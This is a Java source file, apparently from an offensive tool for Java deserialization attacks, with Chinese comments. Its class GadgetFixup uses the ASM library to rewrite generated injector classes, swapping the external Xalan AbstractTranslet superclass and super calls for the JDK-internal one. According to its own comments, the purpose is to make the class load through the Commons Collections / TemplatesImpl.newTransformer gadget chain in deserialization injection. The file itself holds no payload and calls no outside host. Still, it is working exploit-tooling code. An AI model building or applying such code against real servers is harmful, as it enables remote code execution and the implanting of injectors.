package jmg.bridge;

import org.objectweb.asm.ClassAdapter;
import org.objectweb.asm.ClassReader;
import org.objectweb.asm.ClassWriter;
import org.objectweb.asm.MethodAdapter;
import org.objectweb.asm.MethodVisitor;

/**
 * gadget 兼容性修复：XALAN_AbstractTranslet 生成的注入器继承外部 xalan 包
 * 的 {@code org.apache.xalan.xsltc.runtime.AbstractTranslet}，而 Java 反序列化链
 * （CC×TemplatesImpl.newTransformer）的加载器只认 JDK 内置的
 * {@code com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet}，
 * 外部父类会被 TemplatesImpl 拒绝（"已加载 Translet 类, 但无法创建 translet 实例"）。
 *
 * <p>两个父类 API 二进制兼容（JDK 内置类本就是 xalan 的 internal 副本），
 * 注入器对父类的唯一依赖是无参构造器。本类用常量池级重写把类声明的父类
 * 与方法体中的 super 调用统一替换为 JDK 内置父类，使 XALAN gadget 在
 * 反序列化注入场景可用。</p>
 */
final class GadgetFixup {

    static final String XALAN_SUPER = "org/apache/xalan/xsltc/runtime/AbstractTranslet";
    static final String JDK_SUPER = "com/sun/org/apache/xalan/internal/xsltc/runtime/AbstractTranslet";

    private GadgetFixup() {
    }

    /** 判断 class 是否继承外部 xalan 的 AbstractTranslet。委托链中断不视为未命中。 */
    static boolean isXalanSubclass(byte[] code) {
        if (code == null || code.length < 8) {
            return false;
        }
        final boolean[] hit = {false};
        try {
            new ClassReader(code).accept(new ClassAdapter(null) {
                @Override
                public void visit(int version, int access, String name, String signature,
                                  String superName, String[] interfaces) {
                    if (XALAN_SUPER.equals(superName)) {
                        hit[0] = true;
                    }
                }
            }, 0);
        } catch (Throwable ignored) {
            // ClassAdapter(null) 在 visitField 委托时会 NPE；visit 已执行，以 hit 为准
        }
        return hit[0];
    }

    /** 重写父类引用与 super 调用为 JDK 内置 AbstractTranslet。失败时返回 null。 */
    static byte[] rewriteXalanSuperclass(byte[] code) {
        if (code == null || code.length < 8) {
            return null;
        }
        try {
            ClassReader cr = new ClassReader(code);
            ClassWriter cw = new ClassWriter(cr, 0);
            cr.accept(new ClassAdapter(cw) {
                @Override
                public void visit(int version, int access, String name, String signature,
                                  String superName, String[] interfaces) {
                    super.visit(version, access, name, signature,
                            XALAN_SUPER.equals(superName) ? JDK_SUPER : superName, interfaces);
                }

                @Override
                public MethodVisitor visitMethod(int access, String name, String desc,
                                                 String signature, String[] exceptions) {
                    MethodVisitor mv = super.visitMethod(access, name, desc, signature, exceptions);
                    return new MethodAdapter(mv) {
                        @Override
                        public void visitMethodInsn(int opcode, String owner, String mname, String mdesc) {
                            super.visitMethodInsn(opcode,
                                    XALAN_SUPER.equals(owner) ? JDK_SUPER : owner, mname, mdesc);
                        }
                    };
                }
            }, 0);
            return cw.toByteArray();
        } catch (Throwable t) {
            System.err.println("[jmg] XALAN 父类重写失败: " + t);
            return null;
        }
    }
}
